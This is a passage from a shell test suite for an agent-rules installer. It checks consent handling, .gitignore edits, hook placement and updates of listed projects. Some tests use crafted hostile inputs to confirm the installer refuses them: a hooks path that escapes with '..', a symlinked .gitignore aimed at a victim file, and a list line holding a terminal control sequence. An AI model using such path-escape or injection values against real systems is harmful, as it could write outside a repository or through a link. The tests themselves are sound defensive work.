  (cd "$c/hp" && git init -q && git config core.hooksPath "$C/out") || exit 2
  run_ "$c/hp" 1
  [ -z "$(ls -A "$c/out")" ] && has "core.hooksPath points outside it" "$o" && [ -f "$c/hp/.agents/the-agent-kit.json" ] \
    && pass "C11 install writes no git hook where a repo's own core.hooksPath points outside it, and says so" \
    || bad "C11 install wrote hooks outside the repo: $(ls -A "$c/out") $(printf '%s' "$o" | grep -i hook)"
  # A `..` after a folder that does not exist yet cannot be resolved before mkdir creates it: refused.
  mkdir "$c/dd" && (cd "$c/dd" && git init -q && git config core.hooksPath nx/../../escaped) || exit 2
  run_ "$c/dd" 1
  [ ! -e "$c/escaped" ] && [ ! -e "$c/dd/nx" ] && has "core.hooksPath points outside it" "$o" \
    && pass "C11b a core.hooksPath that climbs out with .. gets no hooks either" || bad "C11b hooks written through ..: $(ls -A "$c")"
  for h in commit-msg pre-commit pre-push; do cp "$KIT/hooks/$h" "$c/out/$h"; done
  run_ "$c/hp" 1 uninstall
  [ -f "$c/out/pre-commit" ] && [ -f "$c/out/commit-msg" ] && [ ! -e "$c/hp/.agents/the-agent-kit.json" ] \
    && pass "C12 uninstall removes no git hook outside the repo, even an exact copy of the kit's" \
    || bad "C12 uninstall deleted hooks outside the repo (rc=$rc): $(ls -A "$c/out")"
  rm -rf "$c"
  c=$(mktemp -d) || exit 2; C=$(wq "$c"); mkdir -p "$c/.claude" "$c/p"
  (cd "$c/p" && git init -q) || exit 2
  run_ "$c/p" ""
  [ ! -e "$c/p/AGENTS.md" ] && [ ! -e "$c/p/.agents" ] && ! guard_in && has "Nothing changed in this project either" "$o" \
    && pass "C13 an install without your yes changes neither the machine nor the project" || bad "C13 project installed without consent: $(cd "$c/p" && ls -A)"
  run_ "$c/p" 1
  $PY - "$(wq "$c/p/.agents/the-agent-kit.json")" <<'EOF'
import json, sys, time
p = sys.argv[1]; d = json.load(open(p, encoding="utf-8")); d["kit_time"] = int(time.time()) - 5
json.dump(d, open(p, "w", encoding="utf-8"))
EOF
  run_ "$c/p" 1 uninstall
  [ -f "$c/p/AGENTS.md" ] && ! guard_in && [ ! -e "$c/.the-agent-kit" ] && has "could not be handled" "$o" \
    && pass "C14 a project record that stops the project's half leaves the project as it is; the machine is still uninstalled" \
    || bad "C14 a newer project record blocked or broke uninstall (rc=$rc): $(printf '%s' "$o" | tail -6)"
  rm -rf "$c"
  # C15-C22: Claude Code makes worktrees under .claude/worktrees/, so the project install ignores the folder,
  # keeping every byte of the project's .gitignore, and uninstall takes out only the two lines it added.
  c=$(mktemp -d) || exit 2; C=$(wq "$c"); mkdir -p "$c/.claude"
  pj_() {  # $1 = repo, then install | uninstall and flags -> $o, $rc (the project half, as install.sh runs it)
    r_=$1; a_=$2; shift 2
    rc=0; o=$($PY "$(wq "$KIT/setup/project.py")" "$a_" --root "$(wq "$r_")" --kit "$(wq "$KIT")" --kit-time 0 "$@" 2>&1) || rc=$?
  }
  gi_new() { mkdir "$c/$1" && (cd "$c/$1" && git init -q) || exit 2; }
  gi_new g1; run_ "$c/g1" 1
  [ "$rc" = 0 ] && [ "$(cat "$c/g1/.gitignore")" = "# Claude Code creates worktrees here (added by the-agent-kit)
.claude/worktrees/" ] && git -C "$c/g1" check-ignore -q .claude/worktrees/x \
    && pass "C15 install adds .claude/worktrees/ to a fresh repo's .gitignore, and git then ignores it" \
    || bad "C15 .gitignore not set up (rc=$rc): $(cat "$c/g1/.gitignore" 2>&1)"
  cp "$c/g1/.gitignore" "$c/g1.before"; pj_ "$c/g1" install --apply
  cmp -s "$c/g1/.gitignore" "$c/g1.before" && ! has 'gitignore' "$o" \
    && pass "C16 a second install leaves the .gitignore as it is and says nothing about it" || bad "C16 second install touched .gitignore: $o"
  run_ "$c/g1" 1 uninstall
  [ "$rc" = 0 ] && [ ! -e "$c/g1/.gitignore" ] && has 'remove .claude/worktrees/ from .gitignore' "$o" \
    && pass "C17 uninstall takes the lines out again, and removes the .gitignore the kit created" \
    || bad "C17 uninstall left the kit's .gitignore (rc=$rc): $(cat "$c/g1/.gitignore" 2>&1)"
  # Already ignored, by the same line or a broader one: nothing to do and nothing said, through uninstall too.
  ok=1; for p_ in '.claude/worktrees/' '.claude/'; do
    rm -rf "$c/g2"; gi_new g2; printf 'node_modules/\n%s\n' "$p_" > "$c/g2/.gitignore"; cp "$c/g2/.gitignore" "$c/g2.before"
    pj_ "$c/g2" install --apply; has 'gitignore' "$o" && ok=0; cmp -s "$c/g2/.gitignore" "$c/g2.before" || ok=0
    pj_ "$c/g2" uninstall --apply; has 'gitignore' "$o" && ok=0; cmp -s "$c/g2/.gitignore" "$c/g2.before" || ok=0
  done
  [ "$ok" = 1 ] && pass "C18 a .gitignore that already ignores the folder (also as .claude/) is never touched, by install or uninstall" \
    || bad "C18 an already-ignoring .gitignore changed: $(od -c "$c/g2/.gitignore" | head -3)"
  # No newline at the end, and CRLF: every byte kept, the lines added in the file's own endings, and taken out again.
  gi_new g3; printf 'node_modules/' > "$c/g3/.gitignore"; cp "$c/g3/.gitignore" "$c/g3.before"
  gi_new g4; printf 'a\r\nb\r\n' > "$c/g4/.gitignore"; cp "$c/g4/.gitignore" "$c/g4.before"
  pj_ "$c/g3" install --apply; pj_ "$c/g4" install --apply
  [ "$(od -c < "$c/g3/.gitignore" | tr -s ' \n' ' ')" = "$(printf 'node_modules/\n# Claude Code creates worktrees here (added by the-agent-kit)\n.claude/worktrees/\n' | od -c | tr -s ' \n' ' ')" ] \
    && [ "$(od -c < "$c/g4/.gitignore" | tr -s ' \n' ' ')" = "$(printf 'a\r\nb\r\n# Claude Code creates worktrees here (added by the-agent-kit)\r\n.claude/worktrees/\r\n' | od -c | tr -s ' \n' ' ')" ] \
    && pass "C19 a .gitignore without a final newline, or with CRLF, keeps its bytes and gets the lines in its own endings" \
    || bad "C19 .gitignore bytes changed: $(od -c "$c/g3/.gitignore" | head -2) / $(od -c "$c/g4/.gitignore" | head -2)"
  gi_new g5; printf 'dist/\n' > "$c/g5/.gitignore"; cp "$c/g5/.gitignore" "$c/g5.before"
  pj_ "$c/g5" install --apply; pj_ "$c/g5" uninstall --apply; pj_ "$c/g4" uninstall --apply
  cmp -s "$c/g5/.gitignore" "$c/g5.before" && cmp -s "$c/g4/.gitignore" "$c/g4.before" \
    && pass "C20 install then uninstall leaves an existing .gitignore byte for byte as it was" \
    || bad "C20 uninstall did not restore .gitignore: $(od -c "$c/g5/.gitignore" | head -3) / $(od -c "$c/g4/.gitignore" | head -3)"
  # Without the yes, the change is listed and nothing is written.
  gi_new g6; pj_ "$c/g6" install
  [ "$rc" = 10 ] && has '^  + add .claude/worktrees/ to .gitignore (Claude Code creates worktrees there; unignored they show as untracked files)' "$o" \
    && [ ! -e "$c/g6/.gitignore" ] && pass "C21 without the yes the .gitignore change is listed and nothing is written" \
    || bad "C21 no-consent run wrong (rc=$rc): $(printf '%s' "$o" | grep -i gitignore)"
  # The marker is the record: a line the user wrote is theirs, kept by uninstall.
  gi_new g7; pj_ "$c/g7" install --apply; printf '.claude/worktrees/\n' > "$c/g7/.gitignore"; cp "$c/g7/.gitignore" "$c/g7.before"
  pj_ "$c/g7" uninstall --apply
  cmp -s "$c/g7/.gitignore" "$c/g7.before" && ! has 'gitignore' "$o" \
    && pass "C22 a .claude/worktrees/ line without the kit's marker is the user's: uninstall leaves it" || bad "C22 uninstall took a user's line: $o"
  # A .gitignore that is a link is never written through, on install or uninstall.
  gi_new g8; printf 'theirs\n' > "$c/vic"
  if MSYS=winsymlinks:nativestrict ln -s "$c/vic" "$c/g8/.gitignore" 2>/dev/null && [ -L "$c/g8/.gitignore" ]; then
    pj_ "$c/g8" install --apply; o1=$o
    printf '# Claude Code creates worktrees here (added by the-agent-kit)\n.claude/worktrees/\n' > "$c/vic"
    pj_ "$c/g8" uninstall --apply
    [ -L "$c/g8/.gitignore" ] && has '^  = .gitignore is a link: add .claude/worktrees/ to it by hand' "$o1" \
      && [ "$(cat "$c/vic")" = "# Claude Code creates worktrees here (added by the-agent-kit)
.claude/worktrees/" ] && ! has 'gitignore' "$o" \
      && pass "C23 a .gitignore that is a link is never written through, and the run says to add the line by hand" \
      || bad "C23 a linked .gitignore was written through: $(cat "$c/vic") [$o1]"
  else pass "C23 (this platform cannot create symlinks; skipped)"; fi
  # The kit's lines, then the project un-ignoring the folder on purpose: git still says not ignored, and the
  # lines are never added a second time.
  gi_new g9; pj_ "$c/g9" install --apply; printf '!.claude/worktrees/\n' >> "$c/g9/.gitignore"; cp "$c/g9/.gitignore" "$c/g9.before"
  pj_ "$c/g9" install --apply
  cmp -s "$c/g9/.gitignore" "$c/g9.before" && [ "$(grep -c 'added by the-agent-kit' "$c/g9/.gitignore")" = 1 ] && ! has 'gitignore' "$o" \
    && pass "C24 a project that un-ignores the folder after the kit's lines does not get them a second time" \
    || bad "C24 the worktrees lines were added again: $(cat "$c/g9/.gitignore")"
  # A .gitignore that is a directory: the install goes on, says to add the line by hand, and leaves it alone.
  gi_new g10; mkdir "$c/g10/.gitignore"; printf 'x\n' > "$c/g10/.gitignore/keep"
  run_ "$c/g10" 1; o1=$o; rc1=$rc; run_ "$c/g10" 1 uninstall
  [ "$rc1" = 0 ] && [ "$rc" = 0 ] && has '^  = .gitignore is not a file: add .claude/worktrees/ to your ignore rules by hand' "$o1" \
    && ! has 'gitignore' "$o" && [ "$(ls -A "$c/g10/.gitignore")" = keep ] && [ "$(cat "$c/g10/.gitignore/keep")" = x ] \
    && pass "C25 a .gitignore that is a directory is left alone: the install succeeds and says to add the line by hand" \
    || bad "C25 a directory .gitignore broke the install (rc=$rc1/$rc): $o1 // $o"
  # C26-C30: deleting the kit's two lines is the project's no. The record remembers the kit added them, so a
  # later install leaves the hand-edited .gitignore alone and check calls the project current.
  gi_key() { $PY -c 'import json,sys; sys.exit(0 if json.load(open(sys.argv[1], encoding="utf-8")).get("gitignore") == "added" else 1)' "$(wq "$c/$1/.agents/the-agent-kit.json")"; }
  gi_cut() { grep -v -e 'added by the-agent-kit' -e '^\.claude/worktrees/$' "$c/$1/.gitignore" > "$c/$1.cut"; mv "$c/$1.cut" "$c/$1/.gitignore"; }
  gi_new g11; printf 'dist/\n' > "$c/g11/.gitignore"; run_ "$c/g11" 1
  [ "$rc" = 0 ] && grep -q 'added by the-agent-kit' "$c/g11/.gitignore" && gi_key g11 \
    && pass "C26 an install that adds the lines says so in the record" || bad "C26 no gitignore key in the record (rc=$rc): $(cat "$c/g11/.agents/the-agent-kit.json" 2>&1 | head -3)"
  gi_cut g11; cp "$c/g11/.gitignore" "$c/g11.before"; run_ "$c/g11" 1
  [ "$rc" = 0 ] && cmp -s "$c/g11/.gitignore" "$c/g11.before" && ! has '^  [-+~=!] .*\.gitignore' "$o" && gi_key g11 \
    && pass "C27 lines deleted by hand stay deleted: the next install leaves .gitignore as it is, says nothing, and keeps the key" \
    || bad "C27 the deleted lines came back, or the key went (rc=$rc): $(cat "$c/g11/.gitignore") // $(printf '%s' "$o" | grep -i gitignore)"
  gi_cut g11; run_ "$c/g11" "" check   # cut again, so a C27 that put the lines back cannot pass this
  [ "$rc" = 0 ] && has "files in this project: current" "$o" && ! has "files in this project are not this kit's" "$o" \
    && pass "C28 check calls a project that deleted the lines current" || bad "C28 check warns about the deleted lines (rc=$rc): $(printf '%s' "$o" | grep -E 'WARN|files in')"
  run_ "$c/g11" 1 uninstall; run_ "$c/g11" 1
  [ "$rc" = 0 ] && [ "$(grep -c 'added by the-agent-kit' "$c/g11/.gitignore")" = 1 ] && gi_key g11 \
    && pass "C29 after an uninstall, a fresh install adds the lines again" || bad "C29 fresh install did not add the lines (rc=$rc): $(cat "$c/g11/.gitignore")"
  # An older kit's record has no key: the lines missing from .gitignore are added, as before.
  $PY -c 'import json,sys; p=sys.argv[1]; d=json.load(open(p,encoding="utf-8")); d.pop("gitignore"); json.dump(d,open(p,"w",encoding="utf-8"))' "$(wq "$c/g11/.agents/the-agent-kit.json")"
  gi_cut g11; pj_ "$c/g11" install --apply
  [ "$rc" = 0 ] && [ "$(grep -c 'added by the-agent-kit' "$c/g11/.gitignore")" = 1 ] && gi_key g11 \
    && pass "C30 a record from an older kit (no key) gets the missing lines added, and the key" || bad "C30 older record not handled (rc=$rc): $(cat "$c/g11/.gitignore")"
  # An older kit added the lines but wrote no key, and the lines are still there: the next install
  # records them, so deleting them afterwards is still the project's no.
  $PY -c 'import json,sys; p=sys.argv[1]; d=json.load(open(p,encoding="utf-8")); d.pop("gitignore"); json.dump(d,open(p,"w",encoding="utf-8"))' "$(wq "$c/g11/.agents/the-agent-kit.json")"
  pj_ "$c/g11" install --apply; gi_key g11; k=$?
  gi_cut g11; cp "$c/g11/.gitignore" "$c/g11.before"; pj_ "$c/g11" install --apply
  [ "$rc" = 0 ] && [ "$k" = 0 ] && cmp -s "$c/g11/.gitignore" "$c/g11.before" \
    && pass "C31 lines an older install added (no key) are recorded, so deleting them later stays deleted" \
    || bad "C31 the key was not recorded ($k), or the deleted lines came back (rc=$rc): $(cat "$c/g11/.gitignore")"
  rm -rf "$c"
else
  bad "no python - install / uninstall / check NOT tested"
fi

# ---------- one update for every project ----------
# ~/.the-agent-kit/.projects lists the projects that hold the kit: install adds the one it runs in, the
# session-start check adds the one it starts in. update does the machine, then every listed project, after
# one yes. The list is a file anyone can write, so each line is checked before it is used as a path.
echo "== update for every listed project =="
if [ -n "$PY" ]; then
  wq() { cygpath -m "$1" 2>/dev/null || printf '%s' "$1"; }
  c=$(mktemp -d) || exit 2; C=$(wq "$c"); mkdir -p "$c/.claude" "$c/plain" "$c/p1" "$c/p2" "$c/lean" "$c/bare" "$c/src"
  L="$c/.the-agent-kit/.projects"
  run_() {  # $1 = folder, $2 = AGENT_KIT_APPLY ("" = no consent), then the arguments -> $o, $rc
    d_=$1; a_=$2; shift 2
    rc=0; o=$(cd "$d_" && env HOME="$c" USERPROFILE="$C" AGENT_KIT_APPLY="$a_" AGENT_KIT_REPO="$c/src" sh "$KIT/install.sh" "$@" </dev/null 2>&1) || rc=$?
  }
  listed() { grep -Fxq -- "$(wq "$(cd "$1" && git rev-parse --show-toplevel)")" "$L" 2>/dev/null; }
  stale() {  # $1 = project: old rules above a filled project block
    { head -1 "$1/AGENTS.md"; echo "STALE-RULES-MARKER"; tail -n +2 "$1/AGENTS.md"; } > "$1/A2" \
      && sed 's/Not configured yet\..*fill this in\./Build: make all/' "$1/A2" > "$1/AGENTS.md" && rm -f "$1/A2"
  }
  for p in p1 p2 lean bare; do (cd "$c/$p" && git init -q) || exit 2; done
  run_ "$c/p1" 1; run_ "$c/p2" 1; run_ "$c/lean" 1 install --lean
  listed "$c/p1" && listed "$c/p2" && listed "$c/lean" && [ "$(grep -c . "$L")" = 3 ] \
    && pass "P1 install adds the project it runs in to the list, once" || bad "P1 project list wrong: $(cat "$L" 2>&1)"
  run_ "$c/p1" 1
  [ "$(grep -c . "$L")" = 3 ] && pass "P1b a second install does not list the project twice" || bad "P1b duplicate entry: $(cat "$L")"
  # P2: the session-start check lists the project it starts in when that project holds the kit, and only then.
  kc_() { printf '{"cwd":"%s","source":"startup"}' "$(wq "$1")" | HOME="$C" USERPROFILE="$C" AGENT_KIT_REPO="$C/nowhere" $PY "$KIT/hooks/kit-check.py" 2>/dev/null; }
  : > "$L"; kc_ "$c/p1" >/dev/null; kc_ "$c/p1" >/dev/null; kc_ "$c/bare" >/dev/null; kc_ "$KIT" >/dev/null
  listed "$c/p1" && [ "$(grep -c . "$L")" = 1 ] \
    && pass "P2 the session-start check lists a project that holds the kit, once; never one without it, never the kit's own repo" \
    || bad "P2 session-start registration wrong: $(cat "$L")"
  # The source update downloads: the working tree, as in the update section above.
  (cd "$KIT" && cp -r .gitattributes install.sh AGENTS.md CLAUDE.md hooks docs claude codex setup "$c/src/") || exit 2
  (cd "$c/src" && git init -q -b main && git add -A && git -c user.email=t@e.com -c user.name=T commit -qm "working tree") >/dev/null 2>&1 || exit 2
  # A copy of the kit's checkout that holds a record, as this repo does: it must never be updated from the list.
  mkdir "$c/kc" && (cd "$KIT" && cp -r install.sh AGENTS.md hooks "$c/kc/") && (cd "$c/kc" && git init -q) \
    && mkdir -p "$c/kc/.agents" && cp "$c/p1/.agents/the-agent-kit.json" "$c/kc/.agents/" || exit 2
  cp "$c/kc/AGENTS.md" "$c/kc.before"
  printf '%s\n' "$C/p1" "$C/p2" "$C/lean" "$C/gone" "$C/bare" "$C/kc" "relative/path" "" "$C/p1" > "$L"
  printf '%s[2J
' "$C/p2" >> "$L"   # a control character in a line: never printed, never used
  stale "$c/p1"; stale "$c/p2"; cp "$c/lean/AGENTS.md" "$c/lean.before"; ls -A "$c/lean" > "$c/lean.ls"
  grep -q STALE-RULES-MARKER "$c/p1/AGENTS.md" && grep -q 'Build: make all' "$c/p2/AGENTS.md" || bad "P3 setup: the projects were not made stale"
  # P3: no terminal and no AGENT_KIT_APPLY: the projects are named and nothing in them changes.
  printf 'old\n' > "$c/.the-agent-kit/.kit-version"; run_ "$c/plain" "" update
  grep -q STALE-RULES-MARKER "$c/p1/AGENTS.md" && grep -q STALE-RULES-MARKER "$c/p2/AGENTS.md" && has "$C/p1" "$o" && has "$C/p2" "$o" \
    && pass "P3 update without your yes names the listed projects and changes none of them" \
    || bad "P3 update touched a project without consent, or did not name it (rc=$rc): $(printf '%s' "$o" | tail -6)"
  printf 'old\n' > "$c/.the-agent-kit/.kit-version"; run_ "$c/plain" 1 update
  ok=1; for p in p1 p2; do
    grep -q STALE-RULES-MARKER "$c/$p/AGENTS.md" && ok=0; grep -q 'Build: make all' "$c/$p/AGENTS.md" || ok=0
  done
  [ "$ok" = 1 ] && [ "$rc" = 0 ] && pass "P4 update brings every listed project to the new kit and keeps each project block" \
    || bad "P4 update left a listed project stale or lost its block (rc=$rc): $(printf '%s' "$o" | tail -8)"
  cmp -s "$c/lean/AGENTS.md" "$c/lean.before" && [ "$(ls -A "$c/lean")" = "$(cat "$c/lean.ls")" ] \
    && pass "P5 a lean project stays lean: its stub is untouched and nothing new appears beside it" \
    || bad "P5 a lean project changed: $(ls -A "$c/lean" | tr '\n' ' ')"
  has "$C/gone" "$(printf '%s' "$o" | grep -A6 'Dropped from the list')" && ! grep -Fxq -- "$C/gone" "$L" \
    && pass "P6 a project that moved or was deleted is dropped from the list and named" \
    || bad "P6 a missing project was not dropped and named: $(cat "$L")"
  [ ! -e "$c/bare/AGENTS.md" ] && [ ! -e "$c/bare/.agents" ] && cmp -s "$c/kc/AGENTS.md" "$c/kc.before" && [ ! -e "$c/plain/relative" ]     && ! printf '%s' "$o" | grep -q "$(printf '')" \
    && [ "$(sort "$L")" = "$(printf '%s\n' "$C/lean" "$C/p1" "$C/p2")" ] \
    && pass "P7 a line that is not a project holding the kit (no record, the kit's own checkout, a relative path, a blank, a repeat, a control character) is dropped and nothing is written there" \
    || bad "P7 a bad list line was used or kept: $(cat "$L" | tr '\n' ' '); bare: $(ls -A "$c/bare" | tr '\n' ' ')"
  # P8: the kit is already current, and a listed project is behind: update still brings it current.
  stale "$c/p1"; run_ "$c/plain" 1 update
  has 'already at' "$o" && ! grep -q STALE-RULES-MARKER "$c/p1/AGENTS.md" \
    && pass "P8 update with the kit already current still brings a listed project current" \
    || bad "P8 a stale project was left alone because the kit was current: $(printf '%s' "$o" | tail -5)"
  # P8a: the same update in the styled mode: both projects current, exit 0, the banner once although the
  # installer runs twice (update, then the installer it downloads), each project counted on stderr, and
  # the project lines on stdout still the plain ones under their colours.
  stale "$c/p1"; stale "$c/p2"; printf 'old\n' > "$c/.the-agent-kit/.kit-version"
  rc=0; (cd "$c/plain" && env HOME="$c" USERPROFILE="$C" AGENT_KIT_APPLY=1 AGENT_KIT_UI=full COLUMNS=100 AGENT_KIT_REPO="$c/src" \
    sh "$KIT/install.sh" update </dev/null >"$c/ui.out" 2>"$c/ui.err") || rc=$?
  so=$(sed "s/$(printf '\033')\[[0-9;]*[A-Za-z]//g" "$c/ui.out")
  [ "$rc" = 0 ] && ! grep -q STALE-RULES-MARKER "$c/p1/AGENTS.md" && ! grep -q STALE-RULES-MARKER "$c/p2/AGENTS.md" \
    && [ "$(grep -c 'RULES + GUARDRAILS' "$c/ui.err")" = 1 ] && grep -q 'Project 2 of 3' "$c/ui.err" && grep -q 'Step 3 of 4' "$c/ui.err" \
    && has "^PROJECT $C/p2" "$so" && has '^  ~ update the rules in AGENTS.md' "$so" \
    && pass "P8a a styled update brings the listed projects current, shows the banner once and counts the projects" \
    || bad "P8a styled update wrong (rc=$rc, banners=$(grep -c 'RULES + GUARDRAILS' "$c/ui.err")): $(sed "s/$(printf '\033')\[[0-9;]*[A-Za-z]//g" "$c/ui.err" | grep -i 'step\|project' | tr '\n' '|')"
  # P8d: two projects whose rules are replaced: the compact view asks for the review once, after them both,
  # with the count and then the projects by name; plain text still says it under each project. The scratch
  # file behind it is a fresh temp file, gone after the run.
  stale "$c/p1"; stale "$c/p2"; mkdir -p "$c/tmp"
  rc=0; (cd "$c/plain" && env HOME="$c" USERPROFILE="$C" TMPDIR="$c/tmp" AGENT_KIT_APPLY=1 AGENT_KIT_UI=1 COLUMNS=100 AGENT_KIT_REPO="$c/src" \
    sh "$KIT/install.sh" update </dev/null >"$c/ui.out" 2>"$c/ui.err") || rc=$?
  so=$(sed "s/$(printf '\033')\[[0-9;]*[A-Za-z]//g" "$c/ui.out" | tr -s ' \n' ' ')
  stale "$c/p1"; stale "$c/p2"; run_ "$c/plain" 1 update
  [ "$rc" = 0 ] && [ "$(printf '%s' "$so" | grep -o 'with git diff AGENTS.md' | wc -l | tr -d ' ')" = 1 ] \
    && has 'were replaced in 2 project(s) above' "$so" && has "review each with git diff AGENTS.md $C/p1 $C/p2" "$so" \
    && [ -z "$(ls -A "$c/tmp" | grep '\.rev$')" ] \
    && [ "$(printf '%s\n' "$o" | grep -c 'review with git diff AGENTS.md')" = 2 ] \
    && pass "P8d a compact update over two projects asks for the AGENTS.md review once, with the count; plain text under each" \
    || bad "P8d review line wrong (rc=$rc): compact [$(printf '%s' "$so" | grep -o '.\{60\}with git diff AGENTS.md')] plain $(printf '%s\n' "$o" | grep -c 'review with git diff AGENTS.md')"
  # P8b: one listed project that cannot be updated (its record is from a newer kit) is named, the rest
  # are still brought current, and the run exits non-zero.
  stale "$c/p1"; stale "$c/p2"
  $PY -c 'import json,sys,time; p=sys.argv[1]; d=json.load(open(p,encoding="utf-8")); d["kit_time"]=int(time.time())-5; json.dump(d,open(p,"w",encoding="utf-8"))' "$(wq "$c/p2/.agents/the-agent-kit.json")"
  run_ "$c/plain" 1 update
  [ "$rc" != 0 ] && ! grep -q STALE-RULES-MARKER "$c/p1/AGENTS.md" && grep -q STALE-RULES-MARKER "$c/p2/AGENTS.md" \
    && has "$C/p2 was not brought current" "$o" \
    && pass "P8b a listed project that cannot be updated is named and the others are still brought current" \
    || bad "P8b one failing project stopped the rest, or was not named (rc=$rc): $(printf '%s' "$o" | grep -i 'not brought\|newer kit')"
  # P8c: the same failing project in the compact view (what a terminal shows): one line a project, the
  # reason for the one that failed still on the screen, the other brought current.
  stale "$c/p1"
  rc=0; (cd "$c/plain" && env HOME="$c" USERPROFILE="$C" AGENT_KIT_APPLY=1 AGENT_KIT_UI=1 COLUMNS=100 AGENT_KIT_REPO="$c/src" \
    sh "$KIT/install.sh" update </dev/null >"$c/ui.out" 2>"$c/ui.err") || rc=$?
  so=$(sed "s/$(printf '\033')\[[0-9;]*[A-Za-z]//g" "$c/ui.out")
  [ "$rc" != 0 ] && ! grep -q STALE-RULES-MARKER "$c/p1/AGENTS.md" && has 'installed by a newer kit' "$so" && has "$C/p2 was not brought current" "$so" \
    && has "Project 1 of 3: $C/p1" "$so" && has "Project 2 of 3: $C/p2" "$so" && ! has '^ *+ add ' "$so" && ! has '^  OK:' "$so" \
    && pass "P8c a compact update is a line a project, and still says why one could not be updated" \
    || bad "P8c compact update wrong (rc=$rc): $(printf '%s' "$so" | tail -12)"
  # P8e: a downloaded installer that fails (p2 still refuses) leaves no temp clone behind, and the exit code is its.
  stale "$c/p1"; printf 'old\n' > "$c/.the-agent-kit/.kit-version"; mkdir "$c/tmpd"
  rc=0; o=$(cd "$c/plain" && env HOME="$c" USERPROFILE="$C" AGENT_KIT_APPLY=1 AGENT_KIT_REPO="$c/src" TMPDIR="$c/tmpd" TMP="$C/tmpd" TEMP="$C/tmpd" \
    sh "$KIT/install.sh" update </dev/null 2>&1) || rc=$?
  [ "$rc" != 0 ] && has 'was not brought current' "$o" && [ -z "$(ls -A "$c/tmpd")" ] \
    && pass "P8e a failed update removes its temp clone and still exits non-zero" \
    || bad "P8e failed update left its temp clone, or exited 0 (rc=$rc): $(ls -A "$c/tmpd" | tr '\n' ' ')"
  # P8f: the hand-off shell is terminated while the downloaded installer runs: once that installer ends, the
  # clone is removed and the exit is 143. After exec the background job's id is the hand-off shell itself
  # (TERM, because a background job in a non-interactive shell ignores INT).
  printf 'old\n' > "$c/.the-agent-kit/.kit-version"
  (cd "$c/plain" && exec env HOME="$c" USERPROFILE="$C" AGENT_KIT_APPLY=1 AGENT_KIT_REPO="$c/src" TMPDIR="$c/tmpd" TMP="$C/tmpd" TEMP="$C/tmpd" \
    sh "$KIT/install.sh" update) </dev/null >"$c/i2.out" 2>&1 &
  bg=$!; n=0
  until [ -n "$(ls -A "$c/tmpd")" ] && grep -q 'THE KIT ON THIS MACHINE' "$c/i2.out" || [ "$n" -ge 120 ]; do sleep 0.5; n=$((n + 1)); done
  kill -TERM "$bg" 2>/dev/null; rc=0; wait "$bg" || rc=$?
  [ "$n" -lt 120 ] && [ "$rc" = 143 ] && [ -z "$(ls -A "$c/tmpd")" ] \
    && pass "P8f an update whose hand-off is terminated removes its temp clone and exits 143" \
    || bad "P8f terminated update wrong (rc=$rc, waited $n): left $(ls -A "$c/tmpd" | tr '\n' ' ')"
  # P9: the eight old names are gone: each is an unknown command, exit 2, with the usage line.
  left=""
  for n in --setup --global --extension --update --update-rules --undo --check --project setup global extension update-rules undo; do
    run_ "$c/plain" "" "$n"
    [ "$rc" = 2 ] && has '^Usage: ' "$o" || left="$left $n(rc=$rc)"
  done
  [ -z "$left" ] && pass "P9 the old command names are refused: exit 2 and the usage line" || bad "P9 an old name still runs:$left"
  rm -rf "$c"
else
  bad "no python - update for every project NOT tested"
fi

# ---------- styled output ----------
# A person at a terminal gets a banner, step headers, colour and a spinner. An agent, a pipe and this suite
# get the plain text, unchanged. Two styled views, both forced here without a terminal (no spinner then):
# AGENT_KIT_UI=full is every line in colour, and its stdout with the escape codes taken out is the plain
# stdout, line for line; AGENT_KIT_UI=1 is what a terminal shows, one titled line a stage (K1 onwards).
echo "== styled output =="
if [ -n "$PY" ]; then
  wq() { cygpath -m "$1" 2>/dev/null || printf '%s' "$1"; }
  esc=$(printf '\033')
  dot=$(printf '\342\227\217')   # the banner's dot where the terminal draws it; "#" anywhere else
  strip() { sed "s/${esc}\\[[0-9;]*[A-Za-z]//g"; }
  x=$(mktemp -d) || exit 2
  mkdir -p "$x/h1/.claude" "$x/h2/.claude" "$x/plain"
  ui_() {  # $1 = fake home, $2 = AGENT_KIT_UI ("" = unset), then the arguments -> $x/out, $x/err, $rc
    h_=$1; u_=$2; shift 2
    rc=0; (cd "$x/plain" && env HOME="$h_" USERPROFILE="$(wq "$h_")" AGENT_KIT_APPLY= COLUMNS=100 ${u_:+AGENT_KIT_UI=$u_} \
      sh "$KIT/install.sh" "$@" </dev/null >"$x/out" 2>"$x/err") || rc=$?
  }
  # Both sides go through the same sed: on Windows it drops the carriage return one Python line ends with.
  ui_ "$x/h1" "" check; prc=$rc; strip < "$x/out" > "$x/plain.out"
  ! grep -q "$esc" "$x/out" && [ ! -s "$x/err" ] \
    && pass "X1 without a terminal the output is plain: no escape code, nothing on stderr" || bad "X1 plain output is decorated: $(head -c 200 "$x/err")"
  ui_ "$x/h1" full check
  grep -q "$esc" "$x/out" && strip < "$x/out" | cmp -s - "$x/plain.out" && [ "$rc" = "$prc" ] \
    && pass "X2 styled check: with the escape codes taken out, stdout is the plain stdout, and the exit code is the same" \
    || bad "X2 styled check differs from plain (rc $rc/$prc): $(strip < "$x/out" | diff - "$x/plain.out" | head -6)"
  grep -q 'RULES + GUARDRAILS' "$x/err" && [ "$(strip < "$x/err" | grep -c -e '#   #' -e "$dot   $dot")" -ge 7 ] && ! grep -q "$(printf '\r')" "$x/err" \
    && pass "X3 styled check shows the banner on stderr, and never spins without a terminal" || bad "X3 banner missing, or a spinner ran: $(strip < "$x/err" | head -12)"
  # An install nobody says yes to, in two fresh homes: the same run, plain and styled.
  ui_ "$x/h1" "" install; prc=$rc; sed "s|$x/h1|HOME|g" "$x/out" > "$x/plain.out"
  ui_ "$x/h2" full install
  strip < "$x/out" | sed "s|$x/h2|HOME|g" | cmp -s - "$x/plain.out" && [ "$rc" = "$prc" ] && grep -q 'Step 1 of' "$x/err" \
    && pass "X4 styled install: stdout is the plain stdout under its colours, the steps are numbered on stderr" \
    || bad "X4 styled install differs from plain (rc $rc/$prc): $(strip < "$x/out" | sed "s|$x/h2|HOME|g" | diff - "$x/plain.out" | head -6)"
  rc=0; (cd "$x/plain" && env HOME="$x/h2" USERPROFILE="$(wq "$x/h2")" AGENT_KIT_UI=full NO_COLOR=1 sh "$KIT/install.sh" check </dev/null >"$x/out" 2>"$x/err") || rc=$?
  ! grep -q "$esc" "$x/out" && ! grep -q "$esc" "$x/err" && grep -q 'RULES + GUARDRAILS' "$x/err" \
    && pass "X5 NO_COLOR keeps the layout and drops every escape code" || bad "X5 NO_COLOR still coloured"
  bad_=""
  for a in --help "tidy --json" --print; do
    ui_ "$x/h2" 1 $a
